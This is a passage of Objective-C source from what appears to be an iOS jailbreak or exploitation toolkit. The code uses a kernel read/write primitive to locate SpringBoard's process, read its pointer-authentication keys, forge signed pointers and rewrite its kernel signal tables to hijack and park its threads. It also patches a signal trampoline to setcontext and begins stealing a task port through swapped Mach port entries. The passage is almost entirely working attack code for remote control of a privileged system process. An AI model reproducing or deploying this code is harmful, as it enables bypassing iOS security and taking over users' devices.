        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    selfTask = selfProc + o->proc_task;
    targetTask = targetProc + o->proc_task;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal park target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"signal park target was not SpringBoard");
        goto cleanup;
    }
    if (!RCReadPointer(targetTask + o->task_threads, &targetThread,
                       &operationError, @"signal park first thread") ||
        !RCRead64(targetThread + o->thread_rop_pid, &targetRopKey,
                  &operationError, @"signal park target ROP key") ||
        !RCRead64(targetThread + o->thread_jop_pid, &targetJopKey,
                  &operationError, @"signal park target JOP key") ||
        (targetRopKey | targetJopKey) == 0) {
        if (!operationError) operationError = RCError(143,
            @"signal park target keys were invalid");
        goto cleanup;
    }

    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(kickSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"signal park local sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t selfSigacts = selfProc + o->proc_sigacts;
    uint64_t storedTrampoline = 0;
    if (!RCRead64(selfSigacts + RCSignalTrampolineOffset +
                      kickSignal * sizeof(uint64_t),
                  &storedTrampoline, &operationError,
                  @"signal park local trampoline")) goto cleanup;
    trampoline = storedTrampoline & kDuoUserVAMask;
    if (!trampoline) {
        operationError = RCError(144,
            @"signal park local trampoline was zero");
        goto cleanup;
    }
    if (sigaction(kickSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"signal park local sigaction restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    void *pauseSymbol = dlsym(RTLD_DEFAULT, "pause");
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    pausePC = (uint64_t)(uintptr_t)pauseSymbol & kDuoUserVAMask;
    getpidPC = (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    if (!pausePC || !getpidPC) {
        operationError = RCError(145,
            @"signal park could not resolve pause/getpid");
        goto cleanup;
    }
    if (!RCPreparePACSigner(selfTask, targetRopKey, targetJopKey,
                            &signer, &operationError)) goto cleanup;
    signerPrepared = YES;
    if (!RCExecutePACSigner(&signer,
                            pausePC, 0, getpidPC, 0,
                            &signedPause, &signedGetpid,
                            &operationError)) goto cleanup;
    RCDestroyPACSigner(&signer);
    signerPrepared = NO;

    uint64_t targetSigacts = targetProc + o->proc_sigacts;
    fieldAddress[0] = targetSigacts + kickSignal * sizeof(uint64_t);
    fieldAddress[1] = targetSigacts + parkSignal * sizeof(uint64_t);
    fieldAddress[2] = targetSigacts + RCSignalTrampolineOffset +
        kickSignal * sizeof(uint64_t);
    fieldAddress[3] = targetSigacts + RCSignalTrampolineOffset +
        parkSignal * sizeof(uint64_t);
    fieldAddress[4] = targetSigacts + RCSignalCatchMaskOffset +
        kickSignal * sizeof(uint32_t);
    fieldAddress[5] = targetProc + (o->proc_sigmask & ~7U);
    fieldAddress[6] = targetProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"signal park field %u", index])) goto cleanup;
    }
    if (originalField[0] || originalField[1] ||
        originalField[2] || originalField[3] ||
        (originalField[5] & signalBits) != 0 ||
        ((uint32_t)originalField[6] & signalBits) != 0) {
        operationError = RCError(146,
            @"SpringBoard SIGUSR1/SIGUSR2 state was not unused");
        goto cleanup;
    }
    armedField[0] = signedGetpid;
    armedField[1] = signedPause;
    armedField[2] = trampoline;
    armedField[3] = trampoline;
    armedField[4] = 0;
    armedField[5] = originalField[5] &
        ~((uint64_t)signalBits << 32);
    armedField[6] = originalField[6] | signalBits;

    if (!RCReadSavedStateSparse(targetThread, &baselineState,
                                &baselineHead, &baselineTail,
                                &operationError,
                                @"signal park baseline state")) {
        goto cleanup;
    }
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"signal park arm field %u", index])) {
            goto cleanup;
        }
        writtenFields = index + 1;
    }
    armed = YES;
    RCLog(logger,
        @"RC DUO SIGNAL_PARK armed=1 pid=%d thread=0x%016llx park_signal=%d kick_signal=%d pause=0x%016llx getpid=0x%016llx trampoline=0x%016llx baseline_pc=0x%016llx",
        targetPID, targetThread, parkSignal, kickSignal, pausePC, getpidPC,
        trampoline, baselineTail.pc);

    unsigned changedLogs = 0;
    for (unsigned tick = 0; tick < 600; ++tick) {
        NSError *sampleError = nil;
        uint64_t sampleState = 0;
        RCDuoSavedStateHead sampleHead = {0};
        RCDuoSavedStateTail sampleTail = {0};
        if (RCReadSavedStateSparse(targetThread, &sampleState,
                                   &sampleHead, &sampleTail,
                                   &sampleError,
                                   @"signal park wait state")) {
            if (sampleTail.pc >= pausePC &&
                sampleTail.pc < pausePC + 0x100) {
                parked = YES;
                parkedState = sampleState;
                liveHead = sampleHead;
                liveTail = sampleTail;
                break;
            }
            if (sampleTail.pc != baselineTail.pc && changedLogs < 8) {
                RCLog(logger,
                    @"RC DUO SIGNAL_PARK candidate_pc=0x%016llx baseline=0x%016llx tick=%u",
                    sampleTail.pc, baselineTail.pc, tick);
                ++changedLogs;
            }
        }
        usleep(100000);
    }
    if (!parked) {
        operationError = RCError(147,
            @"SpringBoard did not enter the pause handler in 60 seconds");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_PARK parked=1 thread=0x%016llx state=0x%016llx pc=0x%016llx sp=0x%016llx lr=0x%016llx x0=0x%016llx",
        targetThread, parkedState, liveTail.pc, liveTail.sp, liveTail.lr,
        liveHead.x0);

    unsigned outsideSamples = 0;
    for (unsigned tick = 0; tick < 1800; ++tick) {
        NSError *sampleError = nil;
        uint64_t sampleState = 0;
        RCDuoSavedStateHead sampleHead = {0};
        RCDuoSavedStateTail sampleTail = {0};
        if (RCReadSavedStateSparse(targetThread, &sampleState,
                                   &sampleHead, &sampleTail,
                                   &sampleError,
                                   @"signal park release state")) {
            BOOL stillParked = sampleTail.pc >= pausePC &&
                sampleTail.pc < pausePC + 0x100;
            outsideSamples = stillParked ? 0 : outsideSamples + 1;
            if (outsideSamples >= 3) {
                released = YES;
                liveTail = sampleTail;
                break;
            }
        }
        usleep(100000);
    }
    if (!released) {
        operationError = RCError(148,
            @"SpringBoard pause handler was not kicked in 180 seconds");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_PARK released=1 thread=0x%016llx pc=0x%016llx",
        targetThread, liveTail.pc);

cleanup:
    if (signerPrepared) RCDestroyPACSigner(&signer);
    if (localActionInstalled)
        (void)sigaction(kickSignal, &oldLocalAction, NULL);
    if (writtenFields && (!parked || released)) {
        BOOL restored = YES;
        for (int index = (int)writtenFields - 1; index >= 0; --index) {
            NSError *restoreError = nil;
            if (!RCWriteSavedStateWord(fieldAddress[index],
                                       originalField[index],
                                       &restoreError,
                                       [NSString stringWithFormat:
                                           @"signal park restore field %d",
                                           index])) {
                restored = NO;
                if (!operationError) operationError = restoreError;
            }
        }
        if (restored) {
            writtenFields = 0;
            armed = NO;
            RCLog(logger,
                @"RC DUO SIGNAL_PARK restored=1 fields=%d",
                RCSignalFieldCount);
        }
    }
    if (parked && !released) {
        RCLog(logger,
            @"RC DUO SIGNAL_PARK stranded=1 actions_retained=1 send_SIGUSR1_to_pid_then_rerun_cleanup=1");
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus, [NSString stringWithFormat:
                @"signal park bulk cleanup failed: %@",
                krw_last_error().length ? krw_last_error() : @"unknown"]);
        }
    }
    passed = parked && released && writtenFields == 0 && !operationError;
    if (passed) RCLog(logger,
        @"RC DUO SIGNAL_PARK result=PASS pid=%d parked=1 released=1 restored=1",
        targetPID);
    if (!passed && error) *error = operationError ?: RCError(149,
        @"signal park probe failed");
    return passed;
}

BOOL krw_duo_signal_address_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(150,
            @"signal address probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCodeBytes = 128,
    };
    const int callSignal = SIGUSR2;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo krwInfo = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, localActionInstalled = NO, passed = NO;
    NSMutableString *codeHex = nil;
    struct sigaction oldLocalAction = {0};
    uint64_t selfProc = 0, targetProc = 0;
    uint64_t storedHandler = 0, storedTrampoline = 0;
    uint32_t selfSigreturnValidation = UINT32_MAX;
    uint32_t targetSigreturnValidation = UINT32_MAX;
    uint32_t selfSlide = 0, targetSlide = 0;
    intptr_t trampolineSlide = 0, getpidSlide = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus, [NSString stringWithFormat:
            @"signal address bulk session failed: %@",
            krw_last_error().length ? krw_last_error() : @"unknown"]);
        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    RCDuoProcBSDInfo identity = {0};
    int identityError = 0;
    BOOL identityRead = RCReadProcessIdentity(targetPID, &identity,
                                              &identityError);
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS pid=%d procinfo=%d errno=%d status=%u flags=0x%x start=%llu.%06llu name=%@ live_springboard=%d",
        targetPID, identityRead, identityError, identity.status,
        identity.flags, identity.startSeconds, identity.startMicroseconds,
        RCProcessIdentityName(&identity),
        identityRead && RCProcessIdentityIsLiveSpringBoard(&identity, NULL));
    if (identityRead &&
        !RCProcessIdentityIsLiveSpringBoard(&identity, NULL)) {
        operationError = RCError(159,
            @"target PID was not a live SpringBoard identity");
        goto cleanup;
    }

    if (!RCResolveProcByPID(getpid(), krwInfo.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;
    struct sigaction localAction = {0};
    localAction.sa_handler = RCDuoSignalProbeHandler;
    sigemptyset(&localAction.sa_mask);
    if (sigaction(callSignal, &localAction, &oldLocalAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"signal address local sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    localActionInstalled = YES;
    uint64_t selfSigacts = selfProc + o->proc_sigacts;
    if (!RCRead64(selfSigacts + callSignal * sizeof(uint64_t),
                  &storedHandler, &operationError,
                  @"signal address local handler") ||
        !RCRead64(selfSigacts + RCSignalTrampolineOffset +
                      callSignal * sizeof(uint64_t),
                  &storedTrampoline, &operationError,
                  @"signal address local trampoline") ||
        !RCRead32(selfSigacts + 0x298, &selfSigreturnValidation,
                  &operationError,
                  @"signal address local sigreturn validation")) {
        goto cleanup;
    }
    if (sigaction(callSignal, &oldLocalAction, NULL) != 0) {
        operationError = RCError(errno,
            @"signal address local sigaction restore failed");
        goto cleanup;
    }
    localActionInstalled = NO;

    uint64_t trampoline = storedTrampoline & kDuoUserVAMask;
    uint64_t canonicalHandler =
        (uint64_t)(uintptr_t)RCDuoSignalProbeHandler & kDuoUserVAMask;
    if (!trampoline || storedHandler != RCLocalPACIA(canonicalHandler, 0)) {
        operationError = RCError(153,
            @"signal address PACIA0 or trampoline validation failed");
        goto cleanup;
    }
    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    RCLogAddressMetadata(logger, @"stored_trampoline",
                         (const void *)(uintptr_t)trampoline);
    RCLogAddressMetadata(logger, @"getpid", getpidSymbol);

    static const char *const candidates[] = {
        "__sigtramp", "_sigtramp", "sigtramp", "__sigtramp2",
        "_sigtramp2", "__sigaction", "__sigaction_nobind",
        "__platform_sigaction",
    };
    for (unsigned index = 0;
         index < sizeof(candidates) / sizeof(candidates[0]); ++index) {
        void *candidate = dlsym(RTLD_DEFAULT, candidates[index]);
        if (candidate) {
            RCLogAddressMetadata(logger,
                [NSString stringWithFormat:@"dlsym(%s)", candidates[index]],
                candidate);
        }
    }
    uint8_t code[RCSignalCodeBytes] = {0};
    memcpy(code, (const void *)(uintptr_t)trampoline, sizeof(code));
    codeHex = [NSMutableString string];
    for (unsigned index = 0; index < sizeof(code); ++index) {
        [codeHex appendFormat:@"%02x", code[index]];
    }
    RCLog(logger, @"RC DUO SIGNAL_ADDRESS trampoline_bytes=%@", codeHex);

    if (!RCDyldSlideForAddress((const void *)(uintptr_t)trampoline,
                               &trampolineSlide) ||
        !RCDyldSlideForAddress(getpidSymbol, &getpidSlide) ||
        trampolineSlide < 0 || getpidSlide < 0 ||
        (uint64_t)trampolineSlide > UINT32_MAX ||
        (uint64_t)getpidSlide > UINT32_MAX ||
        !RCResolveProcByPID(targetPID, krwInfo.kernelSlide, &targetProc,
                            &operationError)) goto cleanup;
    char targetName[17] = {0};
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"signal address target name") ||
        strcmp(targetName, "SpringBoard") != 0) {
        if (!operationError) operationError = RCError(40,
            @"signal address target was not SpringBoard");
        goto cleanup;
    }
    uint64_t selfTask = selfProc + o->proc_task;
    uint64_t targetTask = targetProc + o->proc_task;
    if (!RCRead32(selfTask + o->task_shared_region_slide, &selfSlide,
                  &operationError, @"signal address self slide") ||
        !RCRead32(targetTask + o->task_shared_region_slide, &targetSlide,
                  &operationError, @"signal address target slide") ||
        !RCRead32(targetProc + o->proc_sigacts + 0x298,
                  &targetSigreturnValidation, &operationError,
                  @"signal address target sigreturn validation")) {
        goto cleanup;
    }
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    uint64_t firstRopKey = 0, firstJopKey = 0;
    unsigned keyThreads = 0, keyMismatches = 0;
    if (RCReadPointer(listHead, &currentThread, NULL,
                      @"signal address first target thread")) {
        for (unsigned index = 0; index < 32; ++index) {
            uint64_t ropKey = 0, jopKey = 0, nextThread = 0;
            if (!RCRead64(currentThread + o->thread_rop_pid, &ropKey, NULL,
                          @"signal address thread ROP key") ||
                !RCRead64(currentThread + o->thread_jop_pid, &jopKey, NULL,
                          @"signal address thread JOP key")) {
                break;
            }
            if (keyThreads == 0) {
                firstRopKey = ropKey;
                firstJopKey = jopKey;
            } else if (ropKey != firstRopKey || jopKey != firstJopKey) {
                ++keyMismatches;
            }
            ++keyThreads;
            if (!RCReadPointer(currentThread + o->thread_task_threads,
                               &nextThread, NULL,
                               @"signal address next target thread") ||
                nextThread == listHead) {
                break;
            }
            if (nextThread == currentThread) {
                ++keyMismatches;
                break;
            }
            currentThread = nextThread;
        }
    }
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS sigreturn_validation self=%u target=%u thread_keys_sampled=%u key_mismatches=%u",
        selfSigreturnValidation, targetSigreturnValidation, keyThreads,
        keyMismatches);
    unsigned existingActions = 0;
    for (int signalNumber = 1; signalNumber < 32; ++signalNumber) {
        uint64_t signedAction = 0, targetActionTrampoline = 0;
        if (!RCRead64(targetProc + o->proc_sigacts +
                          signalNumber * sizeof(uint64_t),
                      &signedAction, NULL,
                      @"signal address existing action") ||
            !RCRead64(targetProc + o->proc_sigacts +
                          RCSignalTrampolineOffset +
                          signalNumber * sizeof(uint64_t),
                      &targetActionTrampoline, NULL,
                      @"signal address existing trampoline")) {
            continue;
        }
        uint64_t canonicalAction = signedAction & kDuoUserVAMask;
        if (canonicalAction <= 1) continue;
        uint64_t localEquivalent = canonicalAction - targetSlide + selfSlide;
        Dl_info actionInfo = {0};
        BOOL described = dladdr((const void *)(uintptr_t)localEquivalent,
                                &actionInfo) != 0;
        RCLog(logger,
            @"RC DUO SIGNAL_ADDRESS existing_signal=%d handler=0x%016llx trampoline=0x%016llx local_image=%s local_symbol=%s",
            signalNumber, canonicalAction,
            targetActionTrampoline & kDuoUserVAMask,
            described && actionInfo.dli_fname ? actionInfo.dli_fname : "none",
            described && actionInfo.dli_sname ? actionInfo.dli_sname : "none");
        ++existingActions;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS existing_actions=%u", existingActions);
    uint64_t targetTrampoline = trampoline - (uint64_t)trampolineSlide +
        targetSlide;
    uint64_t getpidAddress = (uint64_t)(uintptr_t)getpidSymbol &
        kDuoUserVAMask;
    uint64_t targetGetpid = getpidAddress - (uint64_t)getpidSlide +
        targetSlide;
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS result=PASS self_slide=0x%08x target_slide=0x%08x trampoline_slide=0x%08llx getpid_slide=0x%08llx target_trampoline=0x%016llx target_getpid=0x%016llx writes=0",
        selfSlide, targetSlide, (uint64_t)trampolineSlide,
        (uint64_t)getpidSlide, targetTrampoline, targetGetpid);
    passed = selfSlide == (uint32_t)trampolineSlide &&
        selfSlide == (uint32_t)getpidSlide &&
        targetTrampoline && targetTrampoline <= kDuoUserVAMask &&
        targetGetpid && targetGetpid <= kDuoUserVAMask &&
        keyThreads != 0 && keyMismatches == 0;
    if (!passed) operationError = RCError(160,
        @"signal address slide validation failed");

cleanup:
    if (localActionInstalled)
        (void)sigaction(callSignal, &oldLocalAction, NULL);
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK) {
            passed = NO;
            if (!operationError) operationError = RCError(endStatus,
                @"signal address bulk cleanup failed");
        }
    }
    if (!passed && error) *error = operationError ?: RCError(161,
        @"signal address probe failed");
    return passed;
}

BOOL krw_duo_signal_self_call_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(162,
            @"self signal call probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
        RCSignalCatchMaskOffset = 0x200,
        RCSignalFieldCount = 5,
        RCSigtrampFromPlatformSigaction = 0x1a8,
    };
    const int callSignal = SIGUSR2;
    const uint32_t callBit = UINT32_C(1) << (callSignal - 1);
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, observed = NO, restored = NO, passed = NO;
    uint64_t selfProc = 0;
    uint64_t fieldAddress[RCSignalFieldCount] = {0};
    uint64_t originalField[RCSignalFieldCount] = {0};
    uint64_t armedField[RCSignalFieldCount] = {0};
    unsigned writtenFields = 0;

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"self signal call bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;

    void *platformSigaction = dlsym(RTLD_DEFAULT, "__platform_sigaction");
    uint64_t platformSigactionPC =
        (uint64_t)(uintptr_t)platformSigaction & kDuoUserVAMask;
    uint64_t trampoline = platformSigactionPC +
        RCSigtrampFromPlatformSigaction;
    uint32_t sigtrampEntry = 0, authenticatedCall = 0;
    if (!platformSigactionPC) {
        operationError = RCError(163,
            @"self signal call could not resolve __platform_sigaction");
        goto cleanup;
    }
    memcpy(&sigtrampEntry, (const void *)(uintptr_t)trampoline,
           sizeof(sigtrampEntry));
    memcpy(&authenticatedCall,
           (const void *)(uintptr_t)(trampoline + 0x34),
           sizeof(authenticatedCall));
    if (sigtrampEntry != UINT32_C(0xdac1a7fe) ||
        authenticatedCall != UINT32_C(0xd63f091f)) {
        operationError = RCError(163, [NSString stringWithFormat:
            @"self sigtramp signature mismatch entry=0x%08x call=0x%08x",
            sigtrampEntry, authenticatedCall]);
        goto cleanup;
    }

    uint64_t selfSigacts = selfProc + o->proc_sigacts;
    fieldAddress[0] = selfSigacts + callSignal * sizeof(uint64_t);
    fieldAddress[1] = selfSigacts + RCSignalTrampolineOffset +
        callSignal * sizeof(uint64_t);
    fieldAddress[2] = selfSigacts + RCSignalCatchMaskOffset +
        (callSignal & ~1) * sizeof(uint32_t);
    fieldAddress[3] = selfProc + (o->proc_sigmask & ~7U);
    fieldAddress[4] = selfProc + (o->proc_sigcatch & ~7U);
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCRead64(fieldAddress[index], &originalField[index],
                      &operationError, [NSString stringWithFormat:
                          @"self signal call field %u", index])) {
            goto cleanup;
        }
    }
    if (originalField[0] || originalField[1] ||
        ((uint32_t)originalField[4] & callBit) != 0) {
        operationError = RCError(164,
            @"self SIGUSR2 action was already occupied");
        goto cleanup;
    }

    uint64_t canonicalHandler =
        (uint64_t)(uintptr_t)RCDuoSignalProbeHandler & kDuoUserVAMask;
    armedField[0] = RCLocalPACIA(canonicalHandler, 0);
    armedField[1] = trampoline;
    armedField[2] = originalField[2];
    if (callSignal & 1)
        armedField[2] &= UINT64_C(0x00000000ffffffff);
    else
        armedField[2] &= UINT64_C(0xffffffff00000000);
    armedField[3] = originalField[3] &
        ~((uint64_t)callBit << 32);
    armedField[4] = originalField[4] | callBit;
    for (unsigned index = 0; index < RCSignalFieldCount; ++index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], armedField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"self signal call arm field %u",
                                       index])) goto cleanup;
        writtenFields = index + 1;
    }

    atomic_store_explicit(&gRCDuoSignalProbeCount, 0,
                          memory_order_release);
    if (kill(getpid(), callSignal) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"self signal delivery failed: %s", strerror(errno)]);
        goto cleanup;
    }
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&gRCDuoSignalProbeCount,
                                 memory_order_acquire) != 0) {
            observed = YES;
            break;
        }
        usleep(10000);
    }
    if (!observed) {
        operationError = RCError(165,
            @"direct self SIGUSR2 handler did not run");
        goto cleanup;
    }

cleanup:
    if (writtenFields) {
        BOOL rollbackComplete = YES;
        for (int index = (int)writtenFields - 1; index >= 0; --index) {
            if (!RCWriteSavedStateWord(fieldAddress[index],
                                       originalField[index], NULL,
                                       @"self signal call restore")) {
                rollbackComplete = NO;
            }
        }
        if (rollbackComplete) {
            writtenFields = 0;
            restored = YES;
        }
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus,
                @"self signal call bulk cleanup failed");
        }
    }
    passed = observed && restored && writtenFields == 0 && !operationError;
    RCLog(logger,
        @"RC DUO SIGNAL_SELF result=%@ observed=%d restored=%d validation_default=1",
        passed ? @"PASS" : @"FAIL", observed, restored);
    if (!passed && error) *error = operationError ?: RCError(166,
        @"self signal call probe failed");
    return passed;
}

BOOL krw_duo_signal_setcontext_self_probe(krw_log_block_t logger,
                                           NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(182,
            @"setcontext signal probe requires exact Duo KRW");
        return NO;
    }

    enum {
        RCSignalTrampolineOffset = 0x100,
    };
    const int probeSignal = SIGUSR1;
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    struct sigaction oldAction = {0};
    BOOL actionInstalled = NO, sessionOpen = NO;
    BOOL trampolinePatched = NO, observed = NO, restored = NO;
    uint64_t selfProc = 0, trampolineAddress = 0;
    uint64_t standardTrampoline = 0, signedContext = 0;

    void *setcontextSymbol = dlsym(RTLD_DEFAULT, "setcontext");
    uint64_t setcontextPC =
        (uint64_t)(uintptr_t)setcontextSymbol & kDuoUserVAMask;
    if (!setcontextPC) {
        if (error) *error = RCError(183,
            @"setcontext was absent from the shared cache");
        return NO;
    }

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        if (error) *error = RCError(beginStatus,
            @"setcontext signal bulk session failed");
        return NO;
    }
    sessionOpen = YES;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError)) goto cleanup;

    struct sigaction action = {0};
    action.sa_handler = (void (*)(int))(uintptr_t)
        &gRCDuoSetcontextProbeContext;
    sigemptyset(&action.sa_mask);
    if (sigaction(probeSignal, &action, &oldAction) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"setcontext probe sigaction failed: %s", strerror(errno)]);
        goto cleanup;
    }
    actionInstalled = YES;

    uint64_t selfSigacts = selfProc + o->proc_sigacts;
    uint64_t handlerAddress =
        selfSigacts + probeSignal * sizeof(uint64_t);
    trampolineAddress = selfSigacts + RCSignalTrampolineOffset +
        probeSignal * sizeof(uint64_t);
    if (!RCRead64(handlerAddress, &signedContext, &operationError,
                  @"setcontext signed context catcher") ||
        !RCRead64(trampolineAddress, &standardTrampoline, &operationError,
                  @"setcontext standard trampoline")) goto cleanup;
    uint64_t contextAddress =
        (uint64_t)(uintptr_t)&gRCDuoSetcontextProbeContext & kDuoUserVAMask;
    if ((signedContext & kDuoUserVAMask) != contextAddress ||
        !standardTrampoline) {
        operationError = RCError(184, [NSString stringWithFormat:
            @"setcontext catcher mismatch signed=0x%016llx context=0x%016llx trampoline=0x%016llx",
            signedContext, contextAddress, standardTrampoline]);
        goto cleanup;
    }

    atomic_store_explicit(&gRCDuoSetcontextProbeStage, 1,
                          memory_order_release);
    if (getcontext(&gRCDuoSetcontextProbeContext) != 0) {
        operationError = RCError(errno, [NSString stringWithFormat:
            @"getcontext failed: %s", strerror(errno)]);
        goto cleanup;
    }
    if (atomic_load_explicit(&gRCDuoSetcontextProbeStage,
                             memory_order_acquire) == 2) {
        observed = YES;
        goto cleanup;
    }

    if (!RCWriteSavedStateWord(trampolineAddress, setcontextPC,
                               &operationError,
                               @"setcontext direct trampoline")) {
        goto cleanup;
    }
    trampolinePatched = YES;
    atomic_store_explicit(&gRCDuoSetcontextProbeStage, 2,
                          memory_order_release);
    RCLog(logger,
        @"RC DUO SIGNAL_SETCONTEXT_SELF armed=1 setcontext=0x%016llx catcher=0x%016llx context=0x%016llx",
        setcontextPC, signedContext, contextAddress);
    if (pthread_kill(pthread_self(), probeSignal) != 0) {
        operationError = RCError(errno,
            @"setcontext probe pthread_kill failed");
        goto cleanup;
    }
    operationError = RCError(185,
        @"direct setcontext unexpectedly returned to signal delivery");

cleanup:
    if (trampolinePatched) {
        restored = RCWriteSavedStateWord(
            trampolineAddress, standardTrampoline, NULL,
            @"setcontext trampoline restore");
        trampolinePatched = !restored;
    }
    if (actionInstalled) {
        if (sigaction(probeSignal, &oldAction, NULL) != 0) {
            restored = NO;
            if (!operationError) operationError = RCError(errno,
                @"setcontext probe sigaction restore failed");
        } else if (!trampolinePatched) {
            restored = YES;
        }
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus,
                @"setcontext signal bulk cleanup failed");
        }
    }
    atomic_store_explicit(&gRCDuoSetcontextProbeStage, 0,
                          memory_order_release);
    BOOL passed = observed && restored && !trampolinePatched &&
        !operationError;
    RCLog(logger,
        @"RC DUO SIGNAL_SETCONTEXT_SELF result=%@ observed=%d restored=%d",
        passed ? @"PASS" : @"FAIL", observed, restored);
    if (!passed && error) *error = operationError ?: RCError(186,
        @"self setcontext signal probe failed");
    return passed;
}

static BOOL RCTaskEntryBridge(mach_port_t *taskPort,
                              krw_log_block_t logger,
                              NSError **error) {
    if (taskPort) *taskPort = MACH_PORT_NULL;
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(187,
            @"task entry bridge requires exact Duo KRW");
        return NO;
    }
    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0) {
        if (error) *error = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        return NO;
    }

    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL bulkOpen = NO, entrySwapped = NO, queued = NO, passed = NO;
    mach_port_t queue = MACH_PORT_NULL, donor = MACH_PORT_NULL;
    mach_port_t acquired = MACH_PORT_NULL;
    uint64_t selfProc = 0, targetProc = 0;
    uint64_t selfTask = 0, targetTask = 0;
    uint64_t selfEntry = 0, donorEntry = 0;
    uint64_t rawSelfEntryPort = 0, rawDonorPort = 0;
    uint64_t rawSelfControl = 0, rawTargetControl = 0;
    uint64_t targetControl = 0, targetControlWord = 0;
    uint64_t rawTargetKobject = 0;
    kern_return_t sendKR = KERN_FAILURE, receiveKR = KERN_FAILURE;
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"task entry bridge bulk read begin failed");
        goto cleanup;
    }
    bulkOpen = YES;

    kern_return_t kr = mach_port_allocate(mach_task_self(),
        MACH_PORT_RIGHT_RECEIVE, &queue);
    if (kr != KERN_SUCCESS) {
        operationError = RCError(200,
            [NSString stringWithFormat:
